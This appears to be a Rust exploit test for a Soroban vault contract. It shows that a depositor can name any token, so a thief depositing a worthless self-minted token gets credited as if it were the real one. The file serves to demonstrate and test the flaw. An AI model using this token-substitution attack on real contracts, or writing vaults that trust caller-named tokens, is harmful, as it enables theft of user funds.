// The caller names the token, so a worthless one is credited as if it were real.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let (user, thief) = (Address::generate(&env), Address::generate(&env));
    let real = token_with_balance(&env, &user, 100);
    let worthless = token_with_balance(&env, &thief, 1_000_000);
    let client = VaultClient::new(&env, &env.register(Vault, (real.clone(),)));
    env.mock_all_auths();
    client.deposit(&user, &real, &100);
    assert_eq!(client.balance(&user), 100);

    // The thief signs for their own worthless tokens, which they are entitled to do.
    let _ = client.try_deposit(&thief, &worthless, &1_000_000);
    client.balance(&thief) == 1_000_000
}
